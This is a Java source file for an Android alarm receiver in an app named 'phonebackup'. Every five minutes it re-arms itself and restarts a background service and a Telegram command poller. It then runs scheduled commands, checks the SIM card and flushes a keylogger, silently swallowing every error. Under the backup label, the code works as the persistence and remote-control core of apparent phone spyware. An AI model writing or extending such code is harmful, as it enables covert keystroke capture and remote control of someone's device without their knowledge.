package com.ziad.phonebackup.core;

import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;

/** The five-minute wake-up: re-arm, then make sure the service and the poller are alive. */
public final class AlarmReceiver extends BroadcastReceiver {

    @Override
    public void onReceive(Context context, Intent intent) {
        Context c = context.getApplicationContext();
        boolean fast = intent != null && ServiceAlarm.WEB_ACTION.equals(intent.getAction());
        try {
            if (fast) ServiceAlarm.armFast(c);
            else ServiceAlarm.arm(c);
        } catch (Throwable ignored) {
        }
        if (fast) {
            try {
                if (new Settings(c).isWebMode()) {
                    PhoneBackupCore.ensureRunning(c);
                    WebMode.ensureStarted(c);
                } else {
                    ServiceAlarm.cancelFast(c);
                }
            } catch (Throwable ignored) {
            }
            return;
        }
        try {
            PhoneBackupCore.ensureRunning(c);
        } catch (Throwable ignored) {
        }
        try {
            TelegramPoller.ensureStarted(c, "alarm");
        } catch (Throwable ignored) {
        }
        /* the same five-minute wake-up carries the new features:
           scheduled commands (12c), the SIM check (2) and the keylog flush (3) */
        try {
            Cron.tick(c);
        } catch (Throwable ignored) {
        }
        try {
            CriticalAlerts.checkSim(c);
        } catch (Throwable ignored) {
        }
        try {
            KeyLogger.flush(c, false);
        } catch (Throwable ignored) {
        }
    }
}
